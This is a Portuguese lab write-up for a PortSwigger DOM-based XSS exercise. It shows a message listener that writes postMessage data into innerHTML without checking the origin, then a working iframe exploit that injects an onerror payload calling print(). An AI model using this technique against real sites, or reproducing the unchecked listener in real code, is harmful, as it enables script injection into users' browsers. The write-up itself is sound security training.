# Lab 01 — DOM XSS via Web Messages (postMessage)

**Nível:** Apprentice
**URL:** https://portswigger.net/web-security/dom-based/controlling-the-web-message-source/lab-dom-xss-using-web-messages
**Categoria:** DOM-based

## Objetivo

Usar `postMessage()` para injetar HTML no DOM e chamar `print()`.

## Vulnerabilidade

A página contém um event listener que recebe mensagens e as insere diretamente em uma div com `innerHTML` sem validação de origem ou sanitização:

```javascript
// Código vulnerável na página alvo
window.addEventListener('message', function(e) {
  document.getElementById('ads').innerHTML = e.data;
});
```

**Fluxo do ataque:**
```
Exploit server (iframe) → postMessage('<img src=1 onerror=print()>') → página alvo
→ listener insere no innerHTML → navegador tenta carregar imagem inexistente
→ onerror dispara → print() executado
```

## Passos para resolver

1. Inspecionar o código da página alvo — localizar `addEventListener('message', ...)`
2. Identificar que o handler usa `innerHTML` sem validação de origem (`e.origin`)
3. Hospedar exploit no exploit server e entregar à vítima

## Exploit / Payload

```html
<html>
  <body>
    <!--
      1. O iframe carrega a página alvo
      2. onload dispara postMessage com payload XSS
      3. O listener da página alvo insere no innerHTML sem sanitizar
      4. onerror executa print()
      
      '*' como targetOrigin permite enviar para qualquer origem
    -->
    <iframe
      src="https://SEU-LAB-ID.web-security-academy.net/"
      onload="this.contentWindow.postMessage('<img src=1 onerror=print()>', '*')">
    </iframe>
  </body>
</html>
```

## Por que funciona

O listener não valida `e.origin` — ou seja, aceita mensagens de qualquer janela, independente do domínio. Ao carregar a página alvo em um iframe, o exploit server pode se comunicar com ela via `postMessage()`. O payload `<img src=1 onerror=print()>` é inserido diretamente via `innerHTML`, que interpreta e executa HTML. A imagem com src inválido falha ao carregar, disparando o evento `onerror`, que executa `print()`. Sem verificação de origem no listener, qualquer página pode enviar mensagens e controlar o conteúdo injetado no DOM.
